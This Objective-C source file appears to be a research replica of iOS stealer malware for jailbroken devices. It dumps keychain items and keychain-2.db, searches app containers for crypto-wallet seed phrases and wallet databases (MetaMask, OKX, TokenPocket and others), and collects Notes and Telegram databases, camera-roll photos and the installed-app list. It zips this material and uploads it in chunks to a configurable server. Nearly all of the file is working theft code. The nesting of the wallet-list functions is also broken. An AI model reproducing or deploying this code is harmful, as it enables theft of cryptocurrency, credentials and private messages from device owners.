//
//  WECollect.m — 复刻骨架 L2（越狱环境下的采集 / 打包 / 上传）
//
//  覆盖能力：
//    1. SecItem 导出（本 App 有权限的 group）
//    2. 拷 keychain-2.db（越狱 root 下可读）
//    3. 容器遍历：钱包/备忘录/Telegram 文件（大小写不敏感白名单）
//    4. 相册：直接读 DCIM（越狱下绕开相册权限；原包是绕 TCC，路径不同）
//    5. 已装 App 清单
//    6. zip（store-only 自写）
//    7. 上传：小包直传 / ≥4MB 自动分片（init → PUT chunk → finish + 整体 sha256）
//
//  与样本的差异（L2 不包含 L3）：没有内核漏洞、没有 AKS、没有 RemoteCall、
//  没有 MHA 租借、没有 TCC 绕过、没有伪装界面与反取证。
//

#import "WECollect.h"
#import <UIKit/UIKit.h>
#import <Security/Security.h>
#import <CommonCrypto/CommonHMAC.h>
#import <CommonCrypto/CommonDigest.h>
#import <dispatch/dispatch.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>

#pragma mark - CRC32 / ZIP (store only)

static uint32_t gCRCTable[256];
static void CRCTableInit(void) {
    static BOOL once = NO;
    if (once) return;
    once = YES;
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
        gCRCTable[i] = c;
    }
}
static uint32_t CRC32(const uint8_t *p, size_t n) {
    CRCTableInit();
    uint32_t c = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; i++) c = gCRCTable[(c ^ p[i]) & 0xFF] ^ (c >> 8);
    return c ^ 0xFFFFFFFFu;
}
static void put16(NSMutableData *d, uint16_t v) { [d appendBytes:&v length:2]; }
static void put32(NSMutableData *d, uint32_t v) { [d appendBytes:&v length:4]; }

static NSData *ZipAdd(NSMutableData *zip, NSString *name, NSData *payload) {
    if (!payload) payload = [NSData data];
    NSData *nameData = [name dataUsingEncoding:NSUTF8StringEncoding];
    uint32_t crc = CRC32(payload.bytes, payload.length);
    uint32_t off = (uint32_t)zip.length;

    put32(zip, 0x04034b50); put16(zip, 20); put16(zip, 0x0800); put16(zip, 0);
    put16(zip, 0); put16(zip, 0);
    put32(zip, crc); put32(zip, (uint32_t)payload.length); put32(zip, (uint32_t)payload.length);
    put16(zip, (uint16_t)nameData.length); put16(zip, 0);
    [zip appendData:nameData]; [zip appendData:payload];

    NSMutableData *cd = [NSMutableData data];
    put32(cd, 0x02014b50); put16(cd, 20); put16(cd, 20); put16(cd, 0x0800); put16(cd, 0);
    put16(cd, 0); put16(cd, 0);
    put32(cd, crc); put32(cd, (uint32_t)payload.length); put32(cd, (uint32_t)payload.length);
    put16(cd, (uint16_t)nameData.length); put16(cd, 0); put16(cd, 0);
    put16(cd, 0); put16(cd, 0); put32(cd, 0); put32(cd, off);
    [cd appendData:nameData];
    return cd;
}

static NSData *ZipFinish(NSMutableData *zip, NSArray<NSData *> *central) {
    uint32_t cdStart = (uint32_t)zip.length, cdSize = 0;
    for (NSData *cd in central) { [zip appendData:cd]; cdSize += (uint32_t)cd.length; }
    put32(zip, 0x06054b50); put16(zip, 0); put16(zip, 0);
    put16(zip, (uint16_t)central.count); put16(zip, (uint16_t)central.count);
    put32(zip, cdSize); put32(zip, cdStart); put16(zip, 0);
    return zip;
}

#pragma mark - 采集白名单（与样本字符串一致，比较时统一小写）

static NSArray<NSString *> *WalletFiles(void) {
    return @[
      // imToken / TronLink / 通用
      @"seed.seco", @"seedphrase", @"mnemonic", @"hdseed", @"userhdseed",
      @"wallet", @"wallet-wal", @"wallet-shm",
      @"tronlinkdata.sqlite", @"tronlinkdata.sqlite-wal",
      @"tronlinkgrdbdata.sqlite", @"tronlinkgrdbdata.sqlite-wal",
      @"baddresses.sqlite", @"bcoinaddressinfos.db", @"bcoins.sqlite",
      // BitKeep / Bitpie / Bitget
      @"bitkeep.db", @"com.bitpie.wallet.plist", @"com.bitkeep.os.plist",
      @"com.bitget.wallet.plist",
      // TokenPocket（实测：Documents/db/）
      @"main.sqlite3", @"label.sqlite3", @"main.sqlite3-wal",
      // MetaMask（实测：persistStore/persist-root + mmkv）
      @"persist-root", @"persist-keyringcontroller", @"persist-accountscontroller",
      @"mmkv.default", @"mmkv_backup.db",
      // OKX（实测：Documents/wallet* + OKWalletCore.realm）
      @"okwalletcore.realm", @"coin_meta_realm_backup.realm",
      @"expose", @"dex", @"wallet_coinmeta", @"wallet_dexreferral",
      @"oktrade_watchlist.db",
      // Phantom
      @"simplestorage.db", @"app.phantom.plist", @"rl_persistence.sqlite",
      // —— 以下照抄原包 libWalletExt 的白名单（0x0384xx 段）——
      @"seedphrase", @"hdseed", @"wallet_coinmeta", @"com.okex.apm.db",
      @"mmkv_backup.db", @"mmkv_backup.db-wal", @"engine-persist",
      @"persist", @"reduxpersist", @"sqlcipher",
      @".bitpie.wallet.plist", @".bitget.wallet.plist",
    ];

/* 原包按目录名匹配的规则（路径里出现即收） */
static NSArray<NSString *> *WalletPathHints(void) {
    return @[ @"/keystore/", @"/walletsv2/", @"/documents/wallets/", @"/wallets/", @"/f4secyr/" ];
}
}

/* 非钱包，但同样敏感的内容类文件（备忘录 / 聊天记录）——单独归类，不混进钱包 */
static NSArray<NSString *> *ContentFiles(void) {
    return @[ @"notestore.sqlite", @"notestore.sqlite-wal", @"notestore.sqlite-shm",
              @"db_sqlite", @"db_sqlite-wal", @"db_sqlite-shm",
              @"postbox", @"cache-storage" ];
}

/* 读容器元数据，拿到它属于哪个 App */
static NSString *ContainerBundleID(NSString *base) {
    NSString *m = [base stringByAppendingPathComponent:
                   @".com.apple.mobile_container_manager.metadata.plist"];
    NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:m];
    NSString *bid = d[@"MCMMetadataIdentifier"];
    return [bid isKindOfClass:[NSString class]] ? bid : @"";
}

#pragma mark - 日志（同时写文件，崩溃也能留痕）

static NSString *gLogPath = nil;

static NSString *LogFilePath(void) {
    if (gLogPath) return gLogPath;
    NSArray *cands = @[ @"/var/mobile/Media/ReplicaProbe.log",
                        @"/private/var/mobile/Media/ReplicaProbe.log",
                        @"/tmp/ReplicaProbe.log" ];
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSString *c in cands) {
        if (![fm fileExistsAtPath:c]) [fm createFileAtPath:c contents:nil attributes:nil];
        if ([fm isWritableFileAtPath:c]) { gLogPath = c; break; }
    }
    if (!gLogPath) gLogPath = @"/tmp/ReplicaProbe.log";
    return gLogPath;
}

static void FileLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSDateFormatter *df = [[NSDateFormatter alloc] init];
    [df setDateFormat:@"HH:mm:ss.SSS"];
    NSString *line = [NSString stringWithFormat:@"[%@] %@\n",
                      [df stringFromDate:[NSDate date]], s];
    FILE *f = fopen([LogFilePath() fileSystemRepresentation], "a");
    if (f) { fputs([line UTF8String], f); fflush(f); fclose(f); }
}

static void Log(NSMutableString *buf, NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    [buf appendFormat:@"%@\n", s];
    NSLog(@"[probe] %@", s);
    FileLog(@"%@", s);
}

#pragma mark - 1) 钥匙串

static NSArray<NSDictionary *> *CollectKeychain(NSMutableString *log) {
    NSMutableArray *out = [NSMutableArray array];
    NSArray *classes = @[ (__bridge id)kSecClassGenericPassword,
                          (__bridge id)kSecClassInternetPassword,
                          (__bridge id)kSecClassKey ];
    for (id cls in classes) {
        NSDictionary *q = @{ (__bridge id)kSecClass: cls,
                             (__bridge id)kSecReturnAttributes: @YES,
                             (__bridge id)kSecReturnData: @YES,
                             (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll };
        CFTypeRef res = NULL;
        OSStatus st = SecItemCopyMatching((__bridge CFDictionaryRef)q, &res);
        if (st != errSecSuccess || !res) {
            Log(log, @"keychain %@ -> status=%d", cls, (int)st);
            if (res) CFRelease(res);
            continue;
        }
        NSArray *items = (__bridge_transfer NSArray *)res;
        if (![items isKindOfClass:[NSArray class]]) items = @[ (id)items ];
        for (NSDictionary *it in items) {
            NSData *data = it[(__bridge id)kSecValueData];
            [out addObject:@{ @"cls": @"genp",
                              @"agrp": it[(__bridge id)kSecAttrAccessGroup] ?: @"",
                              @"svce": it[(__bridge id)kSecAttrService] ?: @"",
                              @"acct": it[(__bridge id)kSecAttrAccount] ?: @"",
                              @"size": @(data.length) }];
        }
        Log(log, @"keychain %@ -> %lu 条", cls, (unsigned long)items.count);
    }
    return out;
}

#pragma mark - 2) keychain-2.db

static NSData *CollectKeychainDB(NSMutableString *log) {
    NSString *p = @"/private/var/Keychains/keychain-2.db";
    NSData *d = [NSData dataWithContentsOfFile:p];
    Log(log, @"keychain-2.db -> %@", d ? [NSString stringWithFormat:@"%lu 字节", (unsigned long)d.length] : @"读不到（需 root/越狱）");
    return d;
}

#pragma mark - 3) 容器（钱包 / 备忘录 / Telegram 文件）

static void CollectContainers(NSMutableData *zip, NSMutableArray *central,
                              NSMutableString *log, NSUInteger *hitCount,
                              NSMutableDictionary *map, NSUInteger *contentHits) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *roots = @[ @"/private/var/mobile/Containers/Data/Application",
                        @"/private/var/mobile/Containers/Shared/AppGroup" ];
    NSMutableSet *wnames = [NSMutableSet set];
    for (NSString *w in WalletFiles()) [wnames addObject:w.lowercaseString];
    NSMutableSet *cnames = [NSMutableSet set];
    for (NSString *c in ContentFiles()) [cnames addObject:c.lowercaseString];
    NSMutableSet *seen = [NSMutableSet set];
    for (NSString *root in roots) {
        NSArray *apps = [fm contentsOfDirectoryAtPath:root error:nil];
        if (!apps) { Log(log, @"容器目录不可读: %@", root); continue; }
        for (NSString *uuid in apps) {
            if ([seen containsObject:uuid]) continue;
            [seen addObject:uuid];
            NSString *base = [root stringByAppendingPathComponent:uuid];
            NSString *bid = ContainerBundleID(base);
            if (bid.length) map[uuid] = bid;
            NSArray *all = [fm subpathsAtPath:base];
            for (NSString *rel in all) {
                NSString *leaf = rel.lastPathComponent.lowercaseString;
                BOOL isWallet = [wnames containsObject:leaf];
                if (!isWallet) {
                    NSString *lowpath = rel.lowercaseString;
                    for (NSString *hint in WalletPathHints())
                        if ([lowpath containsString:hint]) { isWallet = YES; break; }
                }
                BOOL isContent = [cnames containsObject:leaf];
                if (!isWallet && !isContent) continue;
                NSData *d = [NSData dataWithContentsOfFile:[base stringByAppendingPathComponent:rel]];
                if (!d.length) continue;
                NSString *arc = [NSString stringWithFormat:@"containers/%@/%@", uuid, rel];
                [central addObject:ZipAdd(zip, arc, d)];
                if (isWallet) {
                    (*hitCount)++;
                    if (*hitCount <= 15)
                        Log(log, @"钱包 %@  %@ (%lu B)", bid.length ? bid : @"?", arc,
                            (unsigned long)d.length);
                } else {
                    (*contentHits)++;
                    if (*contentHits <= 10)
                        Log(log, @"内容 %@  %@ (%lu B)", bid.length ? bid : @"?", arc,
                            (unsigned long)d.length);
                }
            }
        }
    }
    Log(log, @"容器扫描 %lu 个（已去重），钱包文件 %lu，内容文件 %lu",
        (unsigned long)seen.count, (unsigned long)*hitCount, (unsigned long)*contentHits);
}

static NSString *HashFileHead(NSString *path, unsigned long long maxBytes) {
    NSFileHandle *fh = [NSFileHandle fileHandleForReadingAtPath:path];
    if (!fh) return @"";
    CC_SHA256_CTX ctx;
    CC_SHA256_Init(&ctx);
    unsigned long long total = 0;
    while (total < maxBytes) {
        @autoreleasepool {
            NSData *chunk = nil;
            @try {
                NSUInteger want = (NSUInteger)MIN(1024ULL * 1024ULL, maxBytes - total);
                chunk = [fh readDataOfLength:want];
            } @catch (NSException *e) { chunk = nil; }
            if (!chunk.length) break;
            CC_SHA256_Update(&ctx, chunk.bytes, (CC_LONG)chunk.length);
            total += chunk.length;
        }
    }
    @try { [fh closeFile]; } @catch (NSException *e) {}
    uint8_t md[CC_SHA256_DIGEST_LENGTH] = {0};
    CC_SHA256_Final(md, &ctx);
    NSMutableString *hex = [NSMutableString string];
    for (int i = 0; i < 8; i++) [hex appendFormat:@"%02x", md[i]];
    return hex;
}

static void CollectPhotos(NSMutableData *zip, NSMutableArray *central,
                          NSMutableString *log, NSUInteger *countOut) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *root = @"/private/var/mobile/Media/DCIM";
    NSArray *all = [fm subpathsAtPath:root];
    if (!all.count) { Log(log, @"DCIM 读不到（%@）", root); return; }
    NSSet *exts = [NSSet setWithArray:@[ @"jpg", @"jpeg", @"heic", @"heif", @"png" ]];
    const NSUInteger MAX_FILES = 200;
    const unsigned long long MAX_BYTES = 80ull * 1024 * 1024;
    unsigned long long total = 0;
    NSUInteger n = 0;
    for (NSString *rel in all) {
        if (n >= MAX_FILES || total >= MAX_BYTES) break;
        NSString *ext = rel.pathExtension.lowercaseString;
        if (![exts containsObject:ext]) continue;
        NSString *full = [root stringByAppendingPathComponent:rel];
        NSDictionary *attr = [fm attributesOfItemAtPath:full error:nil];
        unsigned long long sz = [attr fileSize];
        if (sz == 0 || sz > 20ull * 1024 * 1024) continue;
        NSData *d = [NSData dataWithContentsOfFile:full];
        if (!d.length) continue;
        [central addObject:ZipAdd(zip, [@"photos/" stringByAppendingString:rel], d)];
        total += d.length; n++;
    }
    Log(log, @"相册: %lu 张 / %.1f MB（上限 %lu 张 / 80MB）", (unsigned long)n, total / 1048576.0, (unsigned long)MAX_FILES);
    if (countOut) *countOut = n;
}

static NSArray<NSDictionary *> *CollectApps(NSMutableString *log) {
    NSMutableArray *out = [NSMutableArray array];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableSet *seenApps = [NSMutableSet set];   // /var 与 /private/var 是同一目录，去重
    const NSUInteger MAX_APPS = 400;
    const unsigned long long HASH_LIMIT = 4ULL * 1024 * 1024;   // 只哈希前 4MB
    for (NSString *root in @[ @"/private/var/containers/Bundle/Application",
                              @"/var/containers/Bundle/Application" ]) {
        NSArray *dirs = [fm contentsOfDirectoryAtPath:root error:nil];
        if (!dirs) continue;
        for (NSString *d in dirs) {
            if (out.count >= MAX_APPS) break;
            if ([seenApps containsObject:d]) continue;
            [seenApps addObject:d];
            @autoreleasepool {
                NSString *p = [root stringByAppendingPathComponent:d];
                NSArray *inner = [fm contentsOfDirectoryAtPath:p error:nil];
                for (NSString *app in inner) {
                    if (out.count >= MAX_APPS) break;
                    if (![app hasSuffix:@".app"]) continue;
                    @autoreleasepool {
                        NSString *bundle = [p stringByAppendingPathComponent:app];
                        NSDictionary *info = nil;
                        @try {
                            info = [NSDictionary dictionaryWithContentsOfFile:
                                    [bundle stringByAppendingPathComponent:@"Info.plist"]];
                        } @catch (NSException *e) { info = nil; }
                        if (![info isKindOfClass:[NSDictionary class]]) continue;
                        NSString *exe = info[@"CFBundleExecutable"];
                        NSString *hex = @"";
                        if ([exe isKindOfClass:[NSString class]] && exe.length) {
                            hex = HashFileHead([bundle stringByAppendingPathComponent:exe], HASH_LIMIT);
                        }
                        [out addObject:@{ @"bundle_id": info[@"CFBundleIdentifier"] ?: @"",
                                          @"name": info[@"CFBundleDisplayName"] ?: info[@"CFBundleName"] ?: @"",
                                          @"hash": hex, @"source": @"replica" }];
                    }
                }
            }
        }
    }
    Log(log, @"已装 App: %lu 个", (unsigned long)out.count);
    return out;
}

#pragma mark - 上传

static NSString *BaseURL(void) {
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    NSString *v = [d stringForKey:@"com.devicesign.baseURL"];
    return v.length ? v : @"http://127.0.0.1:8787";
}

static NSString *HexSHA256(NSData *data) {
    uint8_t md[CC_SHA256_DIGEST_LENGTH] = {0};
    CC_SHA256(data.bytes, (CC_LONG)data.length, md);
    NSMutableString *s = [NSMutableString string];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) [s appendFormat:@"%02x", md[i]];
    return s;
}

static NSString *HMACHex(NSData *body) {
    unsigned char out[CC_SHA256_DIGEST_LENGTH];
    const char *k = "replica-sign-key";
    CCHmac(kCCHmacAlgSHA256, k, strlen(k), body.bytes, body.length, out);
    NSMutableString *s = [NSMutableString string];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) [s appendFormat:@"%02x", out[i]];
    return s;
}

static NSDictionary *Send(NSString *method, NSString *url, NSData *body,
                          NSDictionary<NSString *, NSString *> *extra) {
    NSMutableURLRequest *r = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:url]];
    r.HTTPMethod = method;
    r.timeoutInterval = 120;
    [r setValue:@"PCBrand-001" forHTTPHeaderField:@"X-Brand"];
    [r setValue:@"7289342525" forHTTPHeaderField:@"X-Agent-Code"];
    [r setValue:@"2" forHTTPHeaderField:@"X-Signature-Version"];
    [r setValue:HMACHex(body ?: [NSData data]) forHTTPHeaderField:@"X-Signature"];
    for (NSString *k in extra) [r setValue:extra[k] forHTTPHeaderField:k];
    if (body) r.HTTPBody = body;

    __block NSDictionary *out = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [[[NSURLSession sharedSession] dataTaskWithRequest:r
        completionHandler:^(NSData *d, NSURLResponse *resp, NSError *e) {
            NSInteger code = [(NSHTTPURLResponse *)resp statusCode];
            id j = d ? [NSJSONSerialization JSONObjectWithData:d options:0 error:nil] : nil;
            out = @{ @"status": @(code), @"json": j ?: @{}, @"err": e.localizedDescription ?: @"" };
            dispatch_semaphore_signal(sem);
        }] resume];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 130 * NSEC_PER_SEC));
    return out ?: @{ @"status": @0, @"json": @{}, @"err": @"timeout" };
}

static NSDictionary *UploadDirect(NSData *zip, NSString *filename) {
    NSString *boundary = @"----WExtReplica0001";
    NSMutableData *body = [NSMutableData data];
    [body appendData:[[NSString stringWithFormat:@"--%@\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[[NSString stringWithFormat:
        @"Content-Disposition: form-data; name=\"file\"; filename=\"%@\"\r\n", filename]
        dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[@"Content-Type: application/octet-stream\r\n\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:zip];
    [body appendData:[[NSString stringWithFormat:@"\r\n--%@--\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
    NSDictionary *h = @{ @"Content-Type": [NSString stringWithFormat:@"multipart/form-data; boundary=%@", boundary] };
    return Send(@"POST", [BaseURL() stringByAppendingString:@"/api/v2/uploads"], body, h);
}

static NSDictionary *UploadChunked(NSData *zip, NSString *filename, NSString *kind, NSMutableString *log) {
    const NSUInteger CHUNK = 4 * 1024 * 1024;   // 4MB
    NSDictionary *meta = @{ @"filename": filename, @"kind": kind,
                            @"totalSize": @(zip.length), @"chunkSize": @(CHUNK) };
    NSData *jb = [NSJSONSerialization dataWithJSONObject:meta options:0 error:nil];
    NSDictionary *initResp = Send(@"POST", [BaseURL() stringByAppendingString:@"/api/v2/uploads"], jb,
                                  @{ @"Content-Type": @"application/json" });
    NSDictionary *ji = initResp[@"json"];
    if (![ji[@"ok"] boolValue]) { Log(log, @"分片 init 失败: %@", initResp); return initResp; }
    NSString *uid = ji[@"uploadId"];
    NSInteger expect = [ji[@"expectedChunks"] integerValue];
    NSInteger cs = [ji[@"chunkSize"] integerValue];
    if (cs <= 0) cs = CHUNK;
    Log(log, @"分片: uploadId=%@ 共 %ld 片", uid, (long)expect);
    for (NSInteger i = 0; i < expect; i++) {
        NSRange r = NSMakeRange((NSUInteger)(i * cs), (NSUInteger)MIN((NSInteger)cs, (NSInteger)zip.length - i * cs));
        NSData *part = [zip subdataWithRange:r];
        NSString *cu = [NSString stringWithFormat:@"%@/api/v2/uploads/%@/chunks/%ld", BaseURL(), uid, (long)i];
        NSDictionary *rr = Send(@"PUT", cu, part, @{ @"Content-Type": @"application/octet-stream" });
        NSDictionary *jr = rr[@"json"];
        if (![jr[@"ok"] boolValue]) {
            Log(log, @"分片 %ld 失败: %@", (long)i, rr);
            return rr;
        }
    }
    NSString *fu = [NSString stringWithFormat:@"%@/api/v2/uploads/%@/finish", BaseURL(), uid];
    return Send(@"POST", fu, nil, @{ @"X-Content-Sha256": HexSHA256(zip) });
}

static NSDictionary *UploadZip(NSData *zip, NSString *filename, NSString *kind, NSMutableString *log) {
    if (zip.length >= 4 * 1024 * 1024) return UploadChunked(zip, filename, kind, log);
    return UploadDirect(zip, filename);
}

#pragma mark - 主流程

@implementation WECollect

+ (void)runWithCompletion:(void (^)(NSString *))done {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableString *log = [NSMutableString string];
        FileLog(@"========== 新一次运行 ==========");
        Log(log, @"=== ReplicaProbe 开始 ===");
        Log(log, @"iOS %@  机型 %@", [[UIDevice currentDevice] systemVersion], [[UIDevice currentDevice] model]);
        Log(log, @"base URL = %@", BaseURL());
        Log(log, @"日志文件 = %@", LogFilePath());

        NSArray *kc = @[];
        @try {
            Log(log, @"--- 阶段1 钥匙串 ---");
            kc = CollectKeychain(log);
            Log(log, @"阶段1 完成: %lu 条", (unsigned long)kc.count);
        } @catch (NSException *e) {
            Log(log, @"阶段1 异常: %@ - %@", e.name, e.reason);
        }

        NSData *kcdb = nil;
        @try {
            Log(log, @"--- 阶段2 keychain-2.db ---");
            kcdb = CollectKeychainDB(log);
        } @catch (NSException *e) {
            Log(log, @"阶段2 异常: %@ - %@", e.name, e.reason);
        }

        NSMutableData *zip = [NSMutableData data];
        NSMutableArray *central = [NSMutableArray array];
        NSMutableDictionary *cmap = [NSMutableDictionary dictionary];
        NSUInteger hits = 0, photos = 0, contentHits = 0;
        @try {
            Log(log, @"--- 阶段3 容器遍历 ---");
            CollectContainers(zip, central, log, &hits, cmap, &contentHits);
            Log(log, @"阶段3 完成: 钱包 %lu + 内容 %lu 个文件, zip 累计 %lu B",
                (unsigned long)hits, (unsigned long)contentHits, (unsigned long)zip.length);
        } @catch (NSException *e) {
            Log(log, @"阶段3 异常: %@ - %@", e.name, e.reason);
        }

        @try {
            Log(log, @"--- 阶段4 相册 ---");
            CollectPhotos(zip, central, log, &photos);
            Log(log, @"阶段4 完成: %lu 张, zip 累计 %lu B", (unsigned long)photos, (unsigned long)zip.length);
        } @catch (NSException *e) {
            Log(log, @"阶段4 异常: %@ - %@", e.name, e.reason);
        }

        NSArray *apps = @[];
        @try {
            Log(log, @"--- 阶段5 App 清单 ---");
            apps = CollectApps(log);
        } @catch (NSException *e) {
            Log(log, @"阶段5 异常: %@ - %@", e.name, e.reason);
        }

        // 清单
        NSMutableDictionary *manifest = [NSMutableDictionary dictionary];
        manifest[@"kind"] = @"replica";
        manifest[@"ios"] = [[UIDevice currentDevice] systemVersion];
        manifest[@"model"] = [[UIDevice currentDevice] model];
        manifest[@"keychain_items"] = @(kc.count);
        manifest[@"container_hits"] = @(hits);
        manifest[@"photos"] = @(photos);
        manifest[@"apps"] = @(apps.count);
        manifest[@"content_hits"] = @(contentHits);
        manifest[@"containers"] = cmap;   // uuid -> bundle id，后端据此标注归属与分类
        NSData *mb = [NSJSONSerialization dataWithJSONObject:manifest options:0 error:nil];
        [central addObject:ZipAdd(zip, @"_manifest.json", mb)];
        NSData *zipData = ZipFinish(zip, central);
        Log(log, @"zip: %lu 字节", (unsigned long)zipData.length);

        NSDictionary *up = UploadZip(zipData, @"wallet_replica.zip", @"wallet", log);
        Log(log, @"上传 wallet_replica.zip: status=%@ json=%@", up[@"status"], up[@"json"]);

        if (kcdb.length) {
            NSDictionary *up2 = UploadZip(kcdb, @"keychain-2.db", @"keychain", log);
            Log(log, @"上传 keychain-2.db: status=%@", up2[@"status"]);
        }
        if (kc.count) {
            NSData *j = [NSJSONSerialization dataWithJSONObject:@{ @"items": kc } options:0 error:nil];
            Log(log, @"钥匙串清单回传: status=%@", Send(@"POST", [BaseURL() stringByAppendingString:@"/api/device/apps"], j, nil)[@"status"]);
        }
        if (apps.count) {
            NSData *j = [NSJSONSerialization dataWithJSONObject:@{ @"apps": apps } options:0 error:nil];
            Log(log, @"App 清单回传: status=%@", Send(@"POST", [BaseURL() stringByAppendingString:@"/api/device/apps"], j, nil)[@"status"]);
        }

        Log(log, @"=== 汇总 ===");
        Log(log, @"keychain=%lu  keychain-2.db=%luB  容器=%lu  相册=%lu  App=%lu  zip=%luB",
            (unsigned long)kc.count, (unsigned long)kcdb.length, (unsigned long)hits,
            (unsigned long)photos, (unsigned long)apps.count, (unsigned long)zipData.length);
        dispatch_async(dispatch_get_main_queue(), ^{ if (done) done(log); });
    });
}

@end
